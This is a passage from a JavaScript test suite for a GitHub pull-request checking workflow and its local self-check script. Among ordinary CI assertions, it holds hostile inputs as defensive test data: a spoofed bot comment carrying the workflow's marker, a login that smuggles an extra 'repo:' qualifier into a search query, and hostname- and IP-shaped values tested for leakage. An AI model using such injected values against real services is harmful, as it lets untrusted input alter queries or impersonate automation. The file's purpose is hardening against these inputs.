    assert.ok(y.on.pull_request.paths.includes(p), p);
  }
  assert.deepEqual(y.permissions, { contents: 'read' });
  const steps = y.jobs['pr-check-tests'].steps;
  for (const s of steps.filter(s => /^actions\/checkout@/.test(s.uses || ''))) assert.equal(s.with['persist-credentials'], false);
  assert.ok(steps.some(s => s.run === 'node --test tests/ci/pr-check.test.mjs'));
});

// A stub GitHub client recording every write.
function makeGitHub({ pr, files = [], merged = 0, comments = [], closing = [], issues = {}, openPrs = [] }) {
  const calls = [];
  const rec = (name, fn) => async args => { calls.push([name, args]); return fn ? fn(args) : { data: {} }; };
  const github = {
    paginate: async (fn, args) => (await fn(args)).data,
    graphql: async (q, v) => { calls.push(['graphql', v]); return { repository: { pullRequest: { closingIssuesReferences: { nodes: closing } } } }; },
    rest: {
      pulls: {
        get: rec('pulls.get', () => ({ data: pr })),
        listFiles: rec('pulls.listFiles', () => ({ data: files })),
        list: rec('pulls.list', () => ({ data: openPrs })),
      },
      search: { issuesAndPullRequests: rec('search', () => ({ data: { total_count: merged } })) },
      issues: {
        get: rec('issues.get', ({ issue_number }) => ({ data: issues[issue_number] || { labels: [] } })),
        addLabels: rec('addLabels'), removeLabel: rec('removeLabel'),
        listComments: rec('listComments', () => ({ data: comments })),
        createComment: rec('createComment'), updateComment: rec('updateComment'),
      },
      checks: { create: rec('checks.create') },
    },
  };
  return { github, calls, pr };
}
function makeCore() {
  const c = { failed: null, notices: [], info() {}, warning() {}, notice(m) { c.notices.push(m); }, setFailed(m) { c.failed = m; } };
  return c;
}
async function runWorkflow(mode, stub) {
  const y = yamlToJson(WF);
  const script = y.jobs['pr-check'].steps.find(s => s.with && s.with.script).with.script;
  const env = { ...process.env };
  process.env.GITHUB_WORKSPACE = ROOT;
  if (mode === undefined) delete process.env.PR_CHECK_MODE; else process.env.PR_CHECK_MODE = mode;
  const core = makeCore();
  const context = { repo: { owner: 'asheshgoplani', repo: 'agent-deck' }, payload: { pull_request: { number: stub.pr.number } } };
  const AsyncFunction = Object.getPrototypeOf(async function () {}).constructor;
  try {
    await new AsyncFunction('github', 'context', 'core', script)(stub.github, context, core);
  } finally {
    for (const k of ['GITHUB_WORKSPACE', 'PR_CHECK_MODE']) { if (k in env) process.env[k] = env[k]; else delete process.env[k]; }
  }
  return core;
}
const writes = (calls, name) => calls.filter(c => c[0] === name).map(c => c[1]);

test('workflow advisory (PR_CHECK_MODE unset or not "enforce"): would-return label, neutral check run, job succeeds', async () => {
  for (const mode of [undefined, '', 'ENFORCE', 'advisory']) {
    const pr = mkPR({ body: body({ intent: '' }), labels: [{ name: 'returned' }] });
    const s = makeGitHub({ pr, files: [f('a.go')] });
    const core = await runWorkflow(mode, s);
    assert.equal(core.failed, null, String(mode));
    assert.deepEqual(writes(s.calls, 'addLabels').map(a => a.labels), [['would-return']]);
    assert.deepEqual(writes(s.calls, 'removeLabel').map(a => a.name), ['returned']);
    const [cr] = writes(s.calls, 'checks.create');
    assert.equal(cr.name, 'pr-check (advisory)');
    assert.equal(cr.conclusion, 'neutral');
    assert.equal(cr.head_sha, pr.head.sha);
    assert.match(cr.output.summary, /intent/);
    const [cc] = writes(s.calls, 'createComment');
    assert.match(cc.body, /Advisory week: this will become a required check/);
    assert.ok(cc.body.endsWith('<!-- pr-check -->'));
  }
});

test('workflow enforce: returned label, red check via setFailed, no advisory check run', async () => {
  const pr = mkPR({ body: body({ intent: '' }), labels: [{ name: 'would-return' }] });
  const s = makeGitHub({ pr, files: [f('a.go')] });
  const core = await runWorkflow('enforce', s);
  assert.match(core.failed, /returned this PR: intent/);
  assert.deepEqual(writes(s.calls, 'addLabels').map(a => a.labels), [['returned']]);
  assert.deepEqual(writes(s.calls, 'removeLabel').map(a => a.name), ['would-return']);
  assert.equal(writes(s.calls, 'checks.create').length, 0);
  assert.doesNotMatch(writes(s.calls, 'createComment')[0].body, /advisory/i);
});

test('workflow: all clear removes labels and updates the existing comment, found by exact github-actions[bot] login', async () => {
  const pr = mkPR({ labels: [{ name: 'returned' }, { name: 'would-return' }] });
  const comments = [
    { id: 1, user: { login: 'evil[bot]', type: 'Bot' }, body: 'fake <!-- pr-check -->' },
    { id: 2, user: { login: 'github-actions[bot]', type: 'Bot' }, body: 'old <!-- pr-check -->' },
  ];
  for (const mode of ['enforce', undefined]) {
    const s = makeGitHub({ pr, files: [f('a.go')], comments });
    const core = await runWorkflow(mode, s);
    assert.equal(core.failed, null);
    assert.deepEqual(writes(s.calls, 'removeLabel').map(a => a.name).sort(), ['returned', 'would-return']);
    assert.equal(writes(s.calls, 'addLabels').length, 0);
    const up = writes(s.calls, 'updateComment');
    assert.equal(up.length, 1);
    assert.equal(up[0].comment_id, 2);
    assert.match(up[0].body, /all clear/);
    assert.equal(writes(s.calls, 'createComment').length, 0);
  }
  // no existing comment and all clear: no new comment
  const s = makeGitHub({ pr: mkPR(), files: [f('a.go')] });
  await runWorkflow('enforce', s);
  assert.equal(writes(s.calls, 'createComment').length + writes(s.calls, 'updateComment').length, 0);
});

test('workflow: an unchanged comment is not rewritten (cheap bot-edit runs)', async () => {
  const pr = mkPR({ body: body({ intent: '' }), labels: [{ name: 'would-return' }] });
  const expected = renderComment(evaluate({ pr, files: [f('a.go')], authorMergedCount: 0 }), 'advisory');
  const s = makeGitHub({ pr, files: [f('a.go')], comments: [{ id: 5, user: { login: 'github-actions[bot]' }, body: expected }] });
  await runWorkflow(undefined, s);
  assert.equal(writes(s.calls, 'updateComment').length, 0);
  assert.equal(writes(s.calls, 'createComment').length, 0);
  assert.equal(writes(s.calls, 'addLabels').length, 0);
});

test('workflow: fork PR touching .github/ gets maintainer-review, is not returned and not red', async () => {
  const s = makeGitHub({ pr: mkPR(), files: [f('.github/workflows/x.yml')] });
  const core = await runWorkflow('enforce', s);
  assert.equal(core.failed, null);
  assert.deepEqual(writes(s.calls, 'addLabels').map(a => a.labels), [['maintainer-review']]);
  assert.match(writes(s.calls, 'createComment')[0].body, /Held for a maintainer/);
});

test('workflow: exempt PR is logged only (no comment, no return label, never red)', async () => {
  const pr = mkPR({ body: '', author_association: 'MEMBER', labels: [{ name: 'returned' }] });
  const s = makeGitHub({ pr, files: [f('a.go')] });
  const core = await runWorkflow('enforce', s);
  assert.equal(core.failed, null);
  assert.match(core.notices[0], /exempt \(maintainer\): would return: /);
  assert.deepEqual(writes(s.calls, 'removeLabel').map(a => a.name), ['returned']);
  assert.equal(writes(s.calls, 'createComment').length, 0);
  assert.equal(writes(s.calls, 'search').length, 0);
});

test('workflow: merged-count search uses the login as data; size-ok issue and duplicate PRs feed evaluate', async () => {
  const pr = mkPR({ body: body() + '\nFixes #41\n', changed_files: 60 });
  const s = makeGitHub({
    pr, files: many(60), merged: 0,
    closing: [{ number: 40, repository: { nameWithOwner: 'asheshgoplani/agent-deck' }, labels: { nodes: [{ name: 'size-ok' }] } }],
    issues: { 41: { labels: [{ name: 'bug' }] } },
    openPrs: [{ number: 8, body: 'Closes #41' }, { number: 7, body: 'Fixes #41' }],
  });
  const core = await runWorkflow('enforce', s);
  assert.equal(core.failed, null, 'size-ok on a linked issue: note only');
  assert.equal(writes(s.calls, 'search')[0].q, 'is:pr is:merged author:someone repo:asheshgoplani/agent-deck');
  const c = writes(s.calls, 'createComment')[0].body;
  assert.match(c, /\*\*size\*\*/);
  assert.match(c, /\*\*duplicate-issue\*\*: Another open PR links the same issue: #8\b/);
  // without size-ok and no merged history: returned
  const s2 = makeGitHub({ pr: mkPR({ changed_files: 60 }), files: many(60), merged: 0 });
  assert.match((await runWorkflow('enforce', s2)).failed, /size/);
  // a login that is not a GitHub login shape is never searched
  const s3 = makeGitHub({ pr: mkPR({ user: { login: 'x repo:other/repo', type: 'User' } }), files: [f('a.go')] });
  await runWorkflow('enforce', s3);
  assert.equal(writes(s3.calls, 'search').length, 0);
});

test('workflow: changed_files above the listed files is returned (fail-open closed)', async () => {
  const s = makeGitHub({ pr: mkPR({ changed_files: 3001 }), files: many(3000, 0), merged: 3 });
  const core = await runWorkflow('enforce', s);
  assert.match(core.failed, /file-list-truncated/);
});

test('workflow: a draft fetched fresh is skipped without writes', async () => {
  const s = makeGitHub({ pr: mkPR({ draft: true, body: '' }) });
  const core = await runWorkflow('enforce', s);
  assert.equal(core.failed, null);
  assert.deepEqual(s.calls.map(c => c[0]), ['pulls.get']);
});

// ------------------------------------------------------------ round-1 review fixes

test('workflow: a size-ok issue from another repository never exempts size (only this repo\'s closing issues count)', async () => {
  const foreign = [{ number: 40, repository: { nameWithOwner: 'outsider/own-repo' }, labels: { nodes: [{ name: 'size-ok' }] } }];
  const s = makeGitHub({ pr: mkPR({ changed_files: 60 }), files: many(60), merged: 0, closing: foreign,
    openPrs: [{ number: 8, body: 'Fixes #40' }] });
  const core = await runWorkflow('enforce', s);
  assert.match(core.failed || '', /returned this PR: size/);
  const c = writes(s.calls, 'createComment')[0].body;
  assert.doesNotMatch(c, /duplicate-issue/, 'a foreign issue number never feeds the duplicate lookup');
  assert.equal(writes(s.calls, 'pulls.list').length, 0);
  // a node with no repository field is dropped too
  const s2 = makeGitHub({ pr: mkPR({ changed_files: 60 }), files: many(60), merged: 0, closing: [{ number: 40, labels: { nodes: [{ name: 'size-ok' }] } }] });
  assert.match((await runWorkflow('enforce', s2)).failed || '', /size/);
  // same repo, case-insensitive: still honoured
  const s3 = makeGitHub({ pr: mkPR({ changed_files: 60 }), files: many(60), merged: 0,
    closing: [{ number: 40, repository: { nameWithOwner: 'AsheshGoplani/Agent-Deck' }, labels: { nodes: [{ name: 'size-ok' }] } }] });
  assert.equal((await runWorkflow('enforce', s3)).failed, null);
});

test('workflow: maintainer-review is removed when the hold no longer applies, only if pr-check added it', async () => {
  const ours = { id: 9, user: { login: 'github-actions[bot]' }, body: renderComment(evaluate({ pr: mkPR(), files: [f('.github/x.yml')], authorMergedCount: 0 }), 'enforce') };
  assert.match(ours.body, /<!-- pr-check:hold -->/);
  const pr = mkPR({ labels: [{ name: 'maintainer-review' }] });
  const s = makeGitHub({ pr, files: [f('a.go')], comments: [ours] });
  await runWorkflow('enforce', s);
  assert.deepEqual(writes(s.calls, 'removeLabel').map(a => a.name), ['maintainer-review']);
  assert.doesNotMatch(writes(s.calls, 'updateComment')[0].body, /pr-check:hold/);
  // added by hand (no earlier hold in our comment): kept
  const s2 = makeGitHub({ pr, files: [f('a.go')], comments: [{ id: 9, user: { login: 'github-actions[bot]' }, body: 'old <!-- pr-check -->' }] });
  await runWorkflow('enforce', s2);
  assert.equal(writes(s2.calls, 'removeLabel').length, 0);
  // a hold marker in someone else's comment never removes it
  const s3 = makeGitHub({ pr, files: [f('a.go')], comments: [{ id: 3, user: { login: 'evil' }, body: '<!-- pr-check:hold --> <!-- pr-check -->' }] });
  await runWorkflow('enforce', s3);
  assert.equal(writes(s3.calls, 'removeLabel').length, 0);
  // hold still applies: kept
  const s4 = makeGitHub({ pr, files: [f('.github/x.yml')], comments: [ours] });
  await runWorkflow('enforce', s4);
  assert.equal(writes(s4.calls, 'removeLabel').length, 0);
});

test('workflow: a PR that becomes exempt has its earlier pr-check comment rewritten, never a new one', async () => {
  const old = { id: 4, user: { login: 'github-actions[bot]' }, body: renderComment(evaluate({ pr: mkPR({ body: '' }), files: [f('a.go')], authorMergedCount: 0 }), 'enforce') };
  for (const pr of [mkPR({ body: '', labels: [{ name: 'bad-gate' }, { name: 'returned' }] }), mkPR({ body: '', author_association: 'COLLABORATOR' })]) {
    const s = makeGitHub({ pr, files: [f('a.go')], comments: [old] });
    const core = await runWorkflow('enforce', s);
    assert.equal(core.failed, null);
    const up = writes(s.calls, 'updateComment');
    assert.equal(up.length, 1);
    assert.equal(up[0].comment_id, 4);
    assert.match(up[0].body, /pr-check does not apply to this PR/);
    assert.doesNotMatch(up[0].body, /to fix before review/);
    assert.ok(up[0].body.endsWith('<!-- pr-check -->'));
    assert.equal(writes(s.calls, 'createComment').length, 0);
  }
});

test('workflow: a failed or odd merged-PR search never returns a large PR; underscore logins are searched', async () => {
  const s = makeGitHub({ pr: mkPR({ changed_files: 60 }), files: many(60) });
  s.github.rest.search.issuesAndPullRequests = async () => { throw new Error('API rate limit exceeded'); };
  const core = await runWorkflow('enforce', s);
  assert.equal(core.failed, null);
  assert.match(writes(s.calls, 'createComment')[0].body, /earlier contributor/);
  const s2 = makeGitHub({ pr: mkPR({ changed_files: 60 }), files: many(60) });
  s2.github.rest.search.issuesAndPullRequests = async () => ({ data: {} });
  assert.equal((await runWorkflow('enforce', s2)).failed, null, 'missing total_count = unknown');
  const s3 = makeGitHub({ pr: mkPR({ changed_files: 60, user: { login: 'jdoe_acme', type: 'User' } }), files: many(60), merged: 2 });
  assert.equal((await runWorkflow('enforce', s3)).failed, null);
  assert.equal(writes(s3.calls, 'search')[0].q, 'is:pr is:merged author:jdoe_acme repo:asheshgoplani/agent-deck');
});

test('makeMarker: hostname-shaped tool or model values become unsure; only known tools pass', () => {
  for (const host of ['deckbox.local', 'host.example.com', 'build-01.corp.internal', '10.0.0.1', 'ip-10-0-0-1', 'my-laptop']) {
    const d = sandbox();
    writeTranscript(d, 's', [{ type: 'assistant', message: { model: host } }]);
    const m = makeMarker({ CLAUDE_CONFIG_DIR: d, CLAUDE_SESSION_ID: 's', AGENTDECK_TOOL: host, ANTHROPIC_MODEL: host },
      { agentDeckVersionOutput: 'agent-deck v1.2.3-' + host });
    assertClean(m);
    assert.ok(!m.includes(host), host + ' leaked: ' + m);
    assert.match(m, /model=unsure model_src=none tool=unsure agent-deck=1\.2\.3 /);
  }
  for (const t of ['claude', 'codex', 'gemini', 'opencode', 'kimi', 'shell', 'CLAUDE']) {
    assert.match(makeMarker({ AGENTDECK_TOOL: t }, {}), new RegExp(' tool=' + t.toLowerCase() + ' '));
  }
  assert.match(makeMarker({ AGENTDECK_TOOL: 'myclaude' }, {}), / tool=unsure /, 'custom tool names are not copied');
  for (const ok of ['claude-opus-4-5-20251101', 'gpt-5.1-codex', 'gemini-2.5-pro', 'o3', 'qwen3-coder']) {
    assert.match(makeMarker({ ANTHROPIC_MODEL: ok }, {}), new RegExp('model=' + ok.replace(/\./g, '\\.') + ' model_src=env'));
  }
  assert.equal(pc.parseAgentDeckVersion('agent-deck v1.2.3-rc.1'), '1.2.3-rc.1');
});

test('makeMarker: ai is one of human|assisted|authored or left out, never another value', () => {
  assert.match(makeMarker({}, { ai: 'authored' }), /^<!-- gate:ai=authored model=/);
  for (const ai of [undefined, null, 'unsure', 'none', 'AUTHORED']) {
    const m = makeMarker({}, { ai });
    assert.ok(!m.includes('ai='), m);
    assert.deepEqual(Object.keys(parseMarker(m)).sort(), ['agent-deck', 'intent', 'model', 'model_src', 'tool']);
  }
});

// ------------------------------------------------------------ self-check.sh

function tmpRepo() {
  const d = sandbox();
  const repo = path.join(d, 'repo');
  const g = (...a) => execFileSync('git', ['-C', repo, '-c', 'user.name=t', '-c', 'user.email=t@example.invalid', '-c', 'commit.gpgsign=false', ...a], { encoding: 'utf8' });
  fs.mkdirSync(repo);
  g('init', '-q', '-b', 'base');
  fs.mkdirSync(path.join(repo, '.github/scripts'), { recursive: true });
  fs.copyFileSync(MJS, path.join(repo, '.github/scripts/pr-check.mjs'));
  fs.copyFileSync(path.join(ROOT, '.github/PULL_REQUEST_TEMPLATE.md'), path.join(repo, '.github/PULL_REQUEST_TEMPLATE.md'));
  fs.mkdirSync(path.join(repo, 'skills/agent-deck/scripts/contributing'), { recursive: true });
  fs.copyFileSync(SELF_CHECK, path.join(repo, 'skills/agent-deck/scripts/contributing/self-check.sh'));
  fs.writeFileSync(path.join(repo, 'README.md'), 'x\n');
  g('add', '-A'); g('commit', '-qm', 'base');
  g('checkout', '-qb', 'change');
  fs.writeFileSync(path.join(repo, 'README.md'), 'y\n');
  g('commit', '-qam', 'change');
  return { d, repo };
}
function pathWithout(d, drop) {
  const bin = path.join(d, 'nonode-bin');
  fs.mkdirSync(bin, { recursive: true });
  for (const t of ['bash', 'sh', 'git', 'perl', 'grep', 'awk', 'sed', 'cat', 'mktemp', 'rm', 'head', 'tail', 'tr', 'sort', 'xargs', 'dirname', 'basename', 'wc', 'comm', 'printf', 'env', 'mkdir', 'cp', 'date', 'uname', 'git-upload-pack']) {
    if (drop.includes(t)) continue;
    const w = spawnSync('bash', ['-c', `command -v ${t}`], { encoding: 'utf8' }).stdout.trim();
    if (w && w.startsWith('/')) { try { fs.symlinkSync(w, path.join(bin, t)); } catch {} }
  }
  return bin;
}
function selfCheck(repo, args, env) {
  return spawnSync('bash', [path.join(repo, 'skills/agent-deck/scripts/contributing/self-check.sh'), ...args],
    { cwd: repo, encoding: 'utf8', env: { BASE_REF: 'base', ...env } });
}

test('self-check --pr-body creates the draft and writes the marker as the last line; refresh replaces it', () => {
  const { d, repo } = tmpRepo();
  const bin = stubAgentDeck(d, 'agent-deck v1.16.42');
  const home = path.join(d, 'home'); fs.mkdirSync(home);
  const env = { PATH: bin + ':' + process.env.PATH, HOME: home, CLAUDE_CONFIG_DIR: path.join(d, 'cfg'), AGENTDECK_TOOL: 'claude', ANTHROPIC_MODEL: 'us.anthropic.claude-opus-4-1-20250805-v1:0' };
  const bodyFile = path.join(d, 'pr-body.md');
  let r = selfCheck(repo, ['--pr-body', bodyFile], env);
  assert.ok(fs.existsSync(bodyFile), r.stdout + r.stderr);
  let lines = fs.readFileSync(bodyFile, 'utf8').trimEnd().split('\n');
  assert.equal(lines.at(-1), '<!-- gate:model=claude-opus-4-1-20250805 model_src=env tool=claude agent-deck=1.16.42 intent=no -->');
  assert.equal(lines.filter(l => l.includes('gate:')).length, 1);
  assert.equal(r.status, 1, 'unfilled template fails');
  assert.match(r.stdout, /^FAIL  pr-check\/ai-box/m);
  assert.match(r.stdout, /^FAIL  pr-check\/intent/m);
  // fill it, refresh: one marker, last, now with ai and intent
  fs.writeFileSync(bodyFile, body({ ai: 'assisted', marker: '<!-- gate:ai=human model=x intent=no -->' }) + '\n\n');
  r = selfCheck(repo, ['--pr-body', bodyFile], env);
  lines = fs.readFileSync(bodyFile, 'utf8').trimEnd().split('\n');
  assert.equal(lines.at(-1), '<!-- gate:ai=assisted model=claude-opus-4-1-20250805 model_src=env tool=claude agent-deck=1.16.42 intent=yes -->');
  assert.equal(lines.filter(l => l.includes('gate:')).length, 1);
  assert.equal(r.status, 0, r.stdout);
  for (const id of ['headings', 'ai-box', 'intent', 'model']) assert.match(r.stdout, new RegExp('^PASS  pr-check/' + id, 'm'));
  assert.match(r.stdout, /^PASS  gate-marker/m);
});

test('self-check body lint uses pr-check.mjs: passes locally == passes pr-check', () => {
  const { d, repo } = tmpRepo();
  const env = { PATH: process.env.PATH, HOME: path.join(d, 'h') };
  const cases = [body(), body({ intent: '' }), body({ ai: 'zzz' }), body({ ai: 'authored', model: '' }), body().replace(/^## /gm, '### '), body({ drop: ['User impact'] })];
  for (const [i, b] of cases.entries()) {
    const file = path.join(d, `b${i}.md`);
    fs.writeFileSync(file, b);
    const r = selfCheck(repo, [file], env);
    const local = [...r.stdout.matchAll(/^FAIL  pr-check\/(\S+)/gm)].map(m => m[1]).sort();
    const server = ids(evaluate({ pr: mkPR({ body: b }), files: [f('README.md')] }));
    assert.deepEqual(local, server, `case ${i}: ${r.stdout}`);
    assert.equal(r.status === 0, server.length === 0, `case ${i}`);
  }
});

test('self-check without node falls back to the bash lint with a WARN', () => {
  const { d, repo } = tmpRepo();
  const bin = pathWithout(d, ['node']);
  const file = path.join(d, 'b.md');
  fs.writeFileSync(file, body({ marker: '<!-- gate:ai=authored model=claude-opus-4-x intent=yes -->' }));
  const r = selfCheck(repo, [file], { PATH: bin, HOME: path.join(d, 'h') });
  assert.match(r.stdout, /^WARN  pr-check +node not found/m, r.stdout + r.stderr);
  assert.match(r.stdout, /^PASS  body-headings/m);
  assert.doesNotMatch(r.stdout, /pr-check\//);
  assert.equal(r.status, 0, r.stdout);
});

// ------------------------------------------------------------ round-2 fixes

test('size: unknown merged count falls back to author_association; a first-timer is still returned', () => {
  const big = { files: many(60), authorMergedCount: null };
  for (const assoc of ['FIRST_TIME_CONTRIBUTOR', 'FIRST_TIMER', 'NONE', 'MANNEQUIN', undefined]) {
    assert.deepEqual(ids(evaluate({ ...big, pr: mkPR({ changed_files: 60, author_association: assoc }) })), ['size'], String(assoc));
    assert.deepEqual(ids(evaluate({ files: many(60), pr: mkPR({ changed_files: 60, author_association: assoc }) })), ['size'], 'omitted count, ' + assoc);
  }
  const r = evaluate({ ...big, pr: mkPR({ changed_files: 60, author_association: 'CONTRIBUTOR' }) });
  assert.deepEqual(r.returns, []);
  assert.equal(r.notes[0].id, 'size');
  // a known count always wins over the association
  assert.deepEqual(ids(evaluate({ files: many(60), authorMergedCount: 0, pr: mkPR({ changed_files: 60, author_association: 'CONTRIBUTOR' }) })), ['size']);
  assert.deepEqual(ids(evaluate({ files: many(60), authorMergedCount: 2, pr: mkPR({ changed_files: 60, author_association: 'NONE' }) })), []);
});

test('workflow: an exhausted search API never lets a huge first PR through; the search is retried once', async () => {
  for (const fail of [async () => { throw new Error('API rate limit exceeded'); }, async () => ({ data: {} }), async () => ({ data: { total_count: null } })]) {
    const s = makeGitHub({ pr: mkPR({ changed_files: 60, author_association: 'FIRST_TIME_CONTRIBUTOR' }), files: many(60) });
    let n = 0;
    s.github.rest.search.issuesAndPullRequests = async a => { n++; return fail(a); };
    const core = await runWorkflow('enforce', s);
    assert.match(String(core.failed), /size/);
    assert.equal(n, 2, 'tried twice');
  }
  // first attempt fails, retry succeeds: the real count is used
  const s = makeGitHub({ pr: mkPR({ changed_files: 60, author_association: 'NONE' }), files: many(60) });
  let n = 0;
  s.github.rest.search.issuesAndPullRequests = async () => { n++; if (n === 1) throw new Error('secondary rate limit'); return { data: { total_count: 3 } }; };
  assert.equal((await runWorkflow('enforce', s)).failed, null);
  assert.equal(n, 2);
  // success on the first try: one call only
  const s2 = makeGitHub({ pr: mkPR({ changed_files: 60 }), files: many(60), merged: 0 });
  await runWorkflow('enforce', s2);
  assert.equal(writes(s2.calls, 'search').length, 1);
});

test('fork hold covers every Makefile name GNU make reads', () => {
  for (const p of ['Makefile', 'makefile', 'GNUmakefile', 'sub/makefile', 'sub/GNUmakefile']) {
    assert.equal(evaluate({ pr: mkPR(), files: [f(p)] }).holds.length, 1, p);
  }
  for (const p of ['Makefile.md', 'docs/makefile.txt', 'mymakefile']) assert.deepEqual(evaluate({ pr: mkPR(), files: [f(p)] }).holds, [], p);
});

test('workflow: an exempt (bad-gate) fork PR on a sensitive path gets a hold comment, so the label can go later', async () => {
  const pr = mkPR({ labels: [{ name: 'bad-gate' }] });
  const s = makeGitHub({ pr, files: [f('.github/workflows/x.yml')] });
  const core = await runWorkflow('enforce', s);
  assert.equal(core.failed, null);
  assert.deepEqual(writes(s.calls, 'addLabels').map(a => a.labels), [['maintainer-review']]);
  const created = writes(s.calls, 'createComment');
  assert.equal(created.length, 1);
  assert.match(created[0].body, /pr-check does not apply/);
  assert.match(created[0].body, /<!-- pr-check:hold -->/);
  // next run: the sensitive file is gone, so the label pr-check added is removed
  const ours = { id: 5, user: { login: 'github-actions[bot]' }, body: created[0].body };
  const s2 = makeGitHub({ pr: mkPR({ labels: [{ name: 'bad-gate' }, { name: 'maintainer-review' }] }), files: [f('a.go')], comments: [ours] });
  await runWorkflow('enforce', s2);
  assert.deepEqual(writes(s2.calls, 'removeLabel').map(a => a.name), ['maintainer-review']);
  // an exempt PR without a hold still never gets a new comment
  const s3 = makeGitHub({ pr: mkPR({ labels: [{ name: 'bad-gate' }] }), files: [f('a.go')] });
  await runWorkflow('enforce', s3);
  assert.equal(writes(s3.calls, 'createComment').length, 0);
});

test('makeMarker: only recognised model-id forms pass; host, user and IP shapes become unsure (transcript and env)', () => {
  const bad = ['claude-ip-10-0-0-1', 'claude-10-0-0-1', 'claude-dev', 'claude-alice', 'claude-alice-laptop', 'claude-build01',
    'gpt-corp-internal', 'claude-123456789012', 'claudeip', 'claude-opus-4-5-myhost', 'gemini-2.5-pro-ip-172-31-4-9'];
  for (const v of bad) {
    const d = sandbox();
    writeTranscript(d, 's', [{ type: 'assistant', message: { model: v } }]);
    const t = makeMarker({ CLAUDE_CONFIG_DIR: d, CLAUDE_SESSION_ID: 's' }, {});
    assert.match(t, /model=unsure model_src=none/, 'transcript ' + v + ': ' + t);
    const e = makeMarker({ ANTHROPIC_MODEL: v }, {});
    assert.match(e, /model=unsure model_src=none/, 'env ' + v + ': ' + e);
    assertClean(t); assertClean(e);
  }
  const good = ['claude-opus-4-5-20251101', 'claude-3-5-sonnet-20241022', 'claude-sonnet-4-5', 'claude-haiku-4-5', 'opus',
    'gpt-4o-mini', 'gpt-5.1-codex-max', 'gpt-oss-120b', 'o4-mini', 'gemini-2.5-flash-lite', 'gemini-2.5-pro-preview-06-05',
    'deepseek-v3.1', 'deepseek-r1', 'kimi-k2-thinking', 'glm-4.6', 'grok-code-fast-1', 'llama-3.3-70b-instruct',
    'mistral-large-2411', 'mixtral-8x7b', 'qwen3-coder-plus'];
  for (const v of good) {
    const d = sandbox();
    writeTranscript(d, 's', [{ type: 'assistant', message: { model: v } }]);
    assert.match(makeMarker({ CLAUDE_CONFIG_DIR: d, CLAUDE_SESSION_ID: 's' }, {}), new RegExp('model=' + v.replace(/\./g, '\\.') + ' model_src=session'), v);
  }
});

test('makeMarker: the transcript is read from the end, so a huge transcript still yields the last model', () => {
  const d = sandbox();
  const p = path.join(d, 'projects', 'proj');
  fs.mkdirSync(p, { recursive: true });
  const file = path.join(p, 'big.jsonl');
  // A sparse 600 MB file (no disk used): too big to read into one string.
  // Older assistant lines and a line split across 64 KiB chunks come last.
  const early = JSON.stringify({ type: 'assistant', message: { model: 'claude-haiku-4-5' } }) + '\n';
  const filler = JSON.stringify({ type: 'user', message: { content: 'x'.repeat(100000) } }) + '\n';
  const last = JSON.stringify({ type: 'assistant', message: { model: 'claude-opus-4-5-20251101', content: 'y'.repeat(70000) } }) + '\n';
  const tailText = early + filler + last + JSON.stringify({ type: 'assistant', message: { model: '<synthetic>' } });
  const fd = fs.openSync(file, 'w');
  fs.writeSync(fd, Buffer.from(tailText), 0, Buffer.byteLength(tailText), 600 * 1024 * 1024);
  fs.closeSync(fd);
  assert.match(makeMarker({ CLAUDE_CONFIG_DIR: d, CLAUDE_SESSION_ID: 'big' }, {}), /model=claude-opus-4-5-20251101 model_src=session/);
  // a small file with no trailing newline: the first (only) line is found
  fs.writeFileSync(path.join(p, 'one.jsonl'), JSON.stringify({ type: 'assistant', message: { model: 'claude-sonnet-4-5' } }));
  assert.match(makeMarker({ CLAUDE_CONFIG_DIR: d, CLAUDE_SESSION_ID: 'one' }, {}), /model=claude-sonnet-4-5 model_src=session/);
});

test('self-check (node path) keeps the marker FAILs: placeholders and a marker that disagrees with the box', () => {
  const { d, repo } = tmpRepo();
  const env = { PATH: process.env.PATH, HOME: path.join(d, 'h') };
  const run = (marker, name) => {
    const file = path.join(d, name);
    fs.writeFileSync(file, body({ ai: 'authored', marker }));
    return selfCheck(repo, [file], env);
  };
  let r = run('<!-- gate:ai=<human|assisted|authored> model=<name-or-unsure> intent=<yes|no> -->', 'p.md');
  assert.match(r.stdout, /^FAIL  gate-marker +marker still has template placeholders/m, r.stdout);
  assert.equal(r.status, 1);
  r = run('<!-- gate:ai=human model=unsure model_src=none tool=claude agent-deck=unsure intent=yes -->', 'x.md');
  assert.match(r.stdout, /^FAIL  gate-marker +marker says ai=human but the checked box says authored/m, r.stdout);
  assert.equal(r.status, 1);
  r = run('<!-- gate:ai=authored model=unsure model_src=none tool=claude agent-deck=unsure intent=yes -->', 'ok.md');
  assert.match(r.stdout, /^PASS  gate-marker/m, r.stdout);
  assert.equal(r.status, 0, r.stdout);
  const file = path.join(d, 'notlast.md');
  fs.writeFileSync(file, '<!-- gate:ai=authored model=unsure model_src=none tool=claude agent-deck=unsure intent=yes -->\n\n' + body({ ai: 'authored' }));
  r = selfCheck(repo, [file], env);
  assert.match(r.stdout, /^WARN  gate-marker +marker present but not the last line/m, r.stdout);
});

// ------------------------------------------------------------ pr-ready evidence

const { parseEvidence, evidenceCheck, renderEvidence, writeEvidence, classify, isFixPr, PR_READY_CMD } = pc;
const noEv = o => mkPR({ body: body({ evidence: '' }), ...o });
const withEv = (line, o = {}) => mkPR({ body: body({ evidence: line }), ...o });

test('evidence: a body without the pr-ready line is returned, kindly, with the one-line fix', () => {
  const r = evaluate({ pr: noEv(), files: [f('internal/x.go')] });
  assert.deepEqual(ids(r), ['evidence']);
  const item = r.returns[0];
  assert.match(item.why, /no pr-ready evidence/);
  assert.equal(item.fix, 'Run `' + PR_READY_CMD + '` and paste the refreshed body into the PR description.');
  const c = renderComment(r, 'advisory');
  assert.match(c, /^Thanks for the PR\./);
  assert.match(c, /`make pr-ready PR_BODY=<file>`/);
});

test('evidence: a complete line for the PR head passes (Go, docs-only, fix and non-fix)', () => {
  assert.deepEqual(ids(evaluate({ pr: mkPR(), files: [f('internal/x.go'), f('internal/x_test.go')] })), []);
  assert.deepEqual(ids(evaluate({ pr: mkPR({ title: 'fix: status' }), files: [f('internal/x.go'), f('internal/x_test.go')] })), []);
  const docs = evLine({ steps: 'build:pass,vet:na,lint:na,tests:na,docs:pass,redtest:na,selfreview:ready' });
  assert.deepEqual(ids(evaluate({ pr: withEv(docs, { title: 'docs: typo' }), files: [f('README.md')] })), []);
  assert.deepEqual(ids(evaluate({ pr: withEv(docs, { title: 'fix: typo in the README' }), files: [f('README.md')] })), [], 'a docs-only fix needs no red test');
});

test('evidence: malformed lines are returned and the comment never echoes their values', () => {
  const ok = evLine();
  const cases = [
    ok.replace('pr-ready:v1', 'pr-ready:v2'),
